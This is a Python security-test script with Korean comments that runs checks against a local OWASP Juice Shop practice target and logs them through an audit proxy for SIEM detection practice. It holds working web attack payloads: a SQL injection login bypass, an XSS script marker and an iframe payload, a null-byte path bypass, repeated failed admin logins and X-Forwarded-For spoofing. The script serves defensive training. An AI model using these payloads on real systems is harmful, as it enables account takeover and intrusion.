#!/usr/bin/env python3
# 실습 대상(OWASP Juice Shop)을 상대로 돌리는 보안 점검 모음.
#
# 무엇을 하나
#   잘 알려진 웹 취약점 몇 가지를 실제로 찔러 보고, 됐는지/안 됐는지를 표로 정리한다.
#   기본 대상은 이 폴더에 설치한 실습 대상(보통 http://127.0.0.1:3000) — 이 주소는 감사 프록시를 거치므로, 여기로 보낸
#   요청은 evidence-local/juice-shop-defense/logs 에 기록되고 OpenSearch 를 켜 두었다면
#   practice-juice-shop-* 인덱스로도 들어간다. 즉 "공격"과 "탐지"를 한 번에 볼 수 있다.
#   모든 요청의 User-Agent 에 점검 이름과 실행 ID 를 넣는다(artex-sectest/1.0 (practice; run=<ID>)).
#   감사 프록시는 헤더 가운데 User-Agent 를 기록하므로, SIEM 에서 user_agent 로 이 점검이 만든
#   이벤트만 골라 볼 수 있다. X-Artex-Sectest 헤더에도 같은 ID 를 싣지만 프록시는 기록하지 않는다.
#
# 안전
#   읽기 위주이고 대상을 망가뜨리지 않는다. 상태를 바꾸는 요청은 로그인 시도뿐이며
#   (계정 생성·삭제·변조 없음), 인증 실패 흔적을 만드는 단계도 횟수를 작게 제한한다.
#   일부러 취약하게 만든 연습용 대상에만 쓸 것. 허가받지 않은 시스템에 쓰지 말 것.
#
# 사용법
#   python3 -I scripts/practice-sectest.py                 # 기본 대상
#   python3 -I scripts/practice-sectest.py --target http://127.0.0.1:8791
#   python3 -I scripts/practice-sectest.py --json 결과.json # 표와 함께 JSON 으로도 저장
#   python3 -I scripts/practice-sectest.py --no-auth-noise  # 인증 실패 흔적 만들기 생략
#   python3 -I scripts/practice-sectest.py --forwarded-for 198.51.100.7  # 다른 출발지에서 온 것처럼
#
# 출발지 주소
#   호스트에서 보낸 요청은 감사 프록시에 Docker 게이트웨이 주소로 보인다. --forwarded-for 는 모든 요청에
#   X-Forwarded-For 를 붙인다. 프록시가 게이트웨이를 믿게 해 두면(ARTEX_PRACTICE_TRUSTED_PROXIES=gateway)
#   그 주소가 source_ip 로 기록되고, 아니면 forwarded_for 에만 남는다(클라이언트가 주장한 주소일 뿐이므로).
#
# 종료 코드
#   대상에 닿지 못하면 2, 그 밖에는 0(점검은 게이트가 아니라 보고서다).

import argparse
import base64
import ipaddress
import json
import os
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
import uuid
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]

# ── 터미널 색 (색을 못 쓰면 자동으로 끈다) ──────────────────────────────
class C:
    def __init__(self, on):
        self.R = "\033[31m" if on else ""
        self.G = "\033[32m" if on else ""
        self.Y = "\033[33m" if on else ""
        self.B = "\033[34m" if on else ""
        self.DIM = "\033[2m" if on else ""
        self.BOLD = "\033[1m" if on else ""
        self.X = "\033[0m" if on else ""


# 심각도 → 표시
SEV = {
    "critical": ("심각", "R"),
    "high": ("높음", "R"),
    "medium": ("보통", "Y"),
    "low": ("낮음", "Y"),
    "info": ("정보", "B"),
    "ok": ("양호", "G"),
}


class Tester:
    def __init__(self, target, run_id, timeout, auth_noise, forwarded_for=None):
        self.target = target.rstrip("/")
        self.run_id = run_id
        self.timeout = timeout
        self.auth_noise = auth_noise
        self.forwarded_for = forwarded_for
        self.results = []  # (제목, 심각도, 됐는지, 한 줄 설명)

    # ── HTTP 한 번 ──────────────────────────────────────────────────
    def req(self, method, path, body=None, headers=None):
        url = self.target + path
        data = None
        h = {
            "User-Agent": user_agent(self.run_id),
            "X-Artex-Sectest": self.run_id,
            "Accept": "application/json, text/html;q=0.9, */*;q=0.8",
        }
        if self.forwarded_for:
            h["X-Forwarded-For"] = self.forwarded_for
        if body is not None:
            data = json.dumps(body).encode()
            h["Content-Type"] = "application/json"
        if headers:
            h.update(headers)
        r = urllib.request.Request(url, data=data, method=method, headers=h)
        try:
            # 로컬 대상이므로 시스템 프록시를 거치지 않는다.
            opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
            resp = opener.open(r, timeout=self.timeout)
            return resp.getcode(), dict(resp.headers), resp.read()
        except urllib.error.HTTPError as e:
            return e.code, dict(e.headers), e.read()

    def add(self, title, severity, found, detail):
        self.results.append((title, severity, found, detail))

    # ── 점검들 ──────────────────────────────────────────────────────
    def check_reachable_and_version(self):
        try:
            code, _, body = self.req("GET", "/rest/admin/application-version")
        except Exception as e:
            print(f"대상에 닿지 못했습니다: {self.target}\n  ({e})", file=sys.stderr)
            return None
        ver = "?"
        try:
            ver = json.loads(body).get("version", "?")
        except Exception:
            pass
        self.add(
            "대상 확인 / 버전 노출",
            "info",
            True,
            f"Juice Shop {ver} — /rest/admin/application-version 가 버전을 그대로 알려 줌 (A06 구성요소 식별 단서)",
        )
        return ver

    def check_sqli_login_bypass(self):
        # 고전적인 로그인 우회: 이메일에 ' OR 1=1-- 를 넣으면 첫 사용자(관리자)로 로그인된다.
        code, _, body = self.req(
            "POST", "/rest/user/login",
            body={"email": "' OR 1=1--", "password": "anything"},
        )
        token = email = role = None
        try:
            token = json.loads(body)["authentication"]["token"]
        except Exception:
            pass
        if token:
            try:
                payload = token.split(".")[1]
                payload += "=" * (-len(payload) % 4)
                claims = json.loads(base64.urlsafe_b64decode(payload)).get("data", {})
                email = claims.get("email")
                role = claims.get("role")
            except Exception:
                pass
            self.add(
                "SQL 인젝션 — 로그인 우회",
                "critical",
                True,
                f"email 에 \"' OR 1=1--\" 만 넣고 {email or '사용자'}"
                + (f"({role})" if role else "")
                + " 로 로그인됨. 유효한 JWT 발급 (A03)",
            )
            return token
        self.add(
            "SQL 인젝션 — 로그인 우회",
            "ok",
            False,
            f"우회 실패 (HTTP {code}) — 이 대상은 로그인 우회가 막혀 있는 듯",
        )
        return None

    def check_sqli_error_leak(self):
        # 이메일에 홑따옴표 하나만 넣어 쿼리를 깨뜨려 본다. 오류 본문에 SQL/쿼리가 새면 정보 노출.
        code, _, body = self.req(
            "POST", "/rest/user/login", body={"email": "'", "password": "x"}
        )
        text = body.decode("utf-8", "replace")
        leaked = any(
            k in text for k in ("SQLITE_ERROR", "SELECT *", "syntax error", "sql")
        )
        snippet = " ".join(text.split())[:120]
        if leaked:
            self.add(
                "SQL 인젝션 — 오류 기반 정보 노출",
                "high",
                True,
                f"깨진 쿼리의 오류가 본문에 그대로 노출: …{snippet}… (A03/A05)",
            )
        else:
            self.add(
                "SQL 인젝션 — 오류 기반 정보 노출",
                "ok",
                False,
                f"HTTP {code} — 상세 오류가 새지 않음",
            )

    def check_ftp_exposure(self):
        # serve-index 는 Accept 헤더에 따라 HTML 목록 또는 JSON 목록을 준다. 둘 다 대비한다.
        code, _, body = self.req("GET", "/ftp")
        low = body.lower()
        # 안에 있는 파일 하나를 실제로 읽어 보는 것이 가장 확실한 근거.
        c2, _, _ = self.req("GET", "/ftp/legal.md")
        readable = "/ftp/legal.md" if c2 == 200 else None
        listed = code == 200 and (
            readable is not None or b"legal.md" in low or b"listing directory" in low
        )
        if listed:
            self.add(
                "접근 통제 실패 — /ftp 디렉터리 노출",
                "high",
                True,
                "/ftp 디렉터리 목록이 인증 없이 열림"
                + (f", {readable} 직접 열람 가능" if readable else "")
                + " (A01). .bak/.yml 등은 널바이트 우회(%2500)로 추가 열람 가능",
            )
        else:
            self.add(
                "접근 통제 실패 — /ftp 디렉터리 노출",
                "ok",
                False,
                f"HTTP {code} — 디렉터리 목록이 열리지 않음",
            )

    def check_admin_config(self):
        code, _, body = self.req("GET", "/rest/admin/application-configuration")
        if code == 200 and b"config" in body.lower():
            self.add(
                "보안 설정 오류 — 관리 설정 노출",
                "medium",
                True,
                "/rest/admin/application-configuration 가 인증 없이 전체 설정(JSON)을 반환 (A05)",
            )
        else:
            self.add(
                "보안 설정 오류 — 관리 설정 노출",
                "ok",
                False,
                f"HTTP {code} — 설정이 공개되지 않음",
            )

    def check_metrics(self):
        code, _, body = self.req("GET", "/metrics")
        if code == 200 and b"# HELP" in body:
            self.add(
                "정보 노출 — Prometheus 메트릭 공개",
                "low",
                True,
                "/metrics 가 인증 없이 열림. 내부 지표·엔드포인트 이름 등이 드러남 (A05)",
            )
        else:
            self.add(
                "정보 노출 — Prometheus 메트릭 공개",
                "ok",
                False,
                f"HTTP {code} — 메트릭이 공개되지 않음",
            )

    def check_security_headers(self):
        code, headers, _ = self.req("GET", "/")
        lower = {k.lower(): v for k, v in headers.items()}
        want = {
            "content-security-policy": "medium",
            "strict-transport-security": "low",
            "x-content-type-options": "low",
            "x-frame-options": "low",
        }
        missing = [h for h in want if h not in lower]
        if missing:
            worst = "medium" if "content-security-policy" in missing else "low"
            self.add(
                "보안 설정 오류 — 누락된 보안 헤더",
                worst,
                True,
                "누락: " + ", ".join(missing) + " (A05)",
            )
        else:
            self.add(
                "보안 설정 오류 — 누락된 보안 헤더",
                "ok",
                False,
                "주요 보안 헤더가 모두 존재",
            )

    def check_xss_reflection(self):
        # 검색 질의에 스크립트 조각을 넣어 서버 응답에 그대로 되비치는지 본다.
        marker = f"<script>artex{self.run_id[:6]}</script>"
        path = "/rest/products/search?q=" + urllib.parse.quote(marker)
        code, _, body = self.req("GET", path)
        if marker.encode() in body:
            self.add(
                "XSS — 서버 반사",
                "high",
                True,
                f"검색 질의가 응답 본문에 필터 없이 되비침: {marker} (A03)",
            )
        else:
            self.add(
                "XSS — 서버 반사 / DOM",
                "info",
                False,
                "서버 응답에 반사는 없음. Juice Shop 의 검색 XSS 는 DOM 기반이라 "
                "브라우저에서 확인해야 함: "
                "#/search?q=<iframe src=\"javascript:alert(`xss`)\">",
            )

    def check_auth_noise(self):
        # 탐지용 이벤트 만들기: 관리자 계정에 틀린 비밀번호로 몇 번 로그인 시도 → 401 다발.
        # 공격이 아니라 SIEM 에 "인증 실패" 패턴을 남기는 용도라 횟수를 작게 제한한다.
        n = 5
        codes = []
        for i in range(n):
            code, _, _ = self.req(
                "POST", "/rest/user/login",
                body={"email": "admin@juice-sh.op", "password": f"wrong-{i}"},
            )
            codes.append(code)
            time.sleep(0.2)
        fails = sum(1 for c in codes if c == 401)
        self.add(
            "탐지용 이벤트 — 연속 로그인 실패",
            "info",
            True,
            f"관리자 계정에 틀린 비밀번호로 {n}회 시도 → {fails}회 거부(401). "
            "SIEM 에서 무차별 대입 탐지를 시험해 볼 거리",
        )

    def run(self):
        ver = self.check_reachable_and_version()
        if ver is None:
            return False
        self.check_sqli_login_bypass()
        self.check_sqli_error_leak()
        self.check_ftp_exposure()
        self.check_admin_config()
        self.check_metrics()
        self.check_security_headers()
        self.check_xss_reflection()
        if self.auth_noise:
            self.check_auth_noise()
        return True


def ip_address(text):
    try:
        return ipaddress.ip_address(text)
    except ValueError:
        raise argparse.ArgumentTypeError(f"IP 주소가 아닙니다: {text}") from None


def user_agent(run_id):
    return f"artex-sectest/1.0 (practice; run={run_id})"


def practice_port(env=None, file=ROOT / ".env.local"):
    """The port of this installation's practice target, read as compose reads it:
    the shell first, then .env.local. Two installations on one machine use
    different ports, and the other one's logs are not ours to fill."""
    value = (os.environ if env is None else env).get("ARTEX_PRACTICE_PORT", "")
    if not value and file.exists():
        found = re.findall(r"^\s*ARTEX_PRACTICE_PORT\s*=\s*[\"']?(\d+)", file.read_text(), re.M)
        value = found[-1] if found else ""
    return value or "3000"


def main():
    ap = argparse.ArgumentParser(description="Juice Shop 연습 대상 보안 점검")
    default = f"http://127.0.0.1:{practice_port()}"
    ap.add_argument("--target", default=default, help=f"대상 주소 (기본: {default}, 감사 프록시 경유)")
    ap.add_argument("--timeout", type=float, default=15.0, help="요청 제한 시간(초)")
    ap.add_argument("--json", metavar="경로", help="결과를 JSON 파일로도 저장")
    ap.add_argument("--no-auth-noise", action="store_true",
                    help="탐지용 로그인 실패 만들기 단계를 생략")
    ap.add_argument("--no-color", action="store_true", help="색 끄기")
    ap.add_argument("--forwarded-for", metavar="IP", type=ip_address,
                    help="모든 요청에 X-Forwarded-For 로 붙일 출발지 주소 (감사 프록시가 믿을 때만 source_ip 가 된다)")
    args = ap.parse_args()

    on = sys.stdout.isatty() and not args.no_color
    c = C(on)
    run_id = uuid.uuid4().hex

    print(f"{c.BOLD}■ 보안 점검 — {args.target}{c.X}")
    print(f"{c.DIM}  실행 ID: {run_id}{c.X}")
    if args.forwarded_for:
        print(f"{c.DIM}  X-Forwarded-For: {args.forwarded_for}{c.X}")
    print(f'{c.DIM}  SIEM 조회: user_agent:"{user_agent(run_id)}"  (모든 점검: user_agent:artex-sectest*){c.X}\n')

    forwarded = str(args.forwarded_for) if args.forwarded_for else None
    t = Tester(args.target, run_id, args.timeout, not args.no_auth_noise, forwarded)
    ok = t.run()
    if not ok:
        sys.exit(2)

    # 표 출력
    counts = {}
    vuln_found = 0
    for title, sev, found, detail in t.results:
        label, color = SEV[sev]
        col = getattr(c, color)
        mark = "●" if found else "○"
        if found and sev not in ("ok", "info"):
            vuln_found += 1
        counts[sev] = counts.get(sev, 0) + (1 if found and sev not in ("ok", "info") else 0)
        print(f"  {col}{mark} [{label}]{c.X} {c.BOLD}{title}{c.X}")
        print(f"       {c.DIM}{detail}{c.X}")

    print(f"\n{c.BOLD}■ 요약{c.X}")
    order = ["critical", "high", "medium", "low"]
    parts = [f"{SEV[s][0]} {counts.get(s,0)}" for s in order if counts.get(s, 0)]
    print(f"  확인된 취약점 {vuln_found}건" + (f" ({', '.join(parts)})" if parts else ""))
    print(f"  {c.DIM}모든 요청은 감사 프록시에 기록됨 → evidence-local/juice-shop-defense/logs/audit.jsonl{c.X}")
    print(f"  {c.DIM}OpenSearch 대시보드: http://127.0.0.1:5602/app/dashboards#/view/artex-siem-overview{c.X}")

    if args.json:
        payload = {
            "target": args.target,
            "run_id": run_id,
            "created": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
            "findings": [
                {"title": ti, "severity": se, "found": fo, "detail": de}
                for ti, se, fo, de in t.results
            ],
        }
        with open(args.json, "w", encoding="utf-8") as f:
            json.dump(payload, f, ensure_ascii=False, indent=2)
        print(f"  결과 저장: {args.json}")


if __name__ == "__main__":
    main()
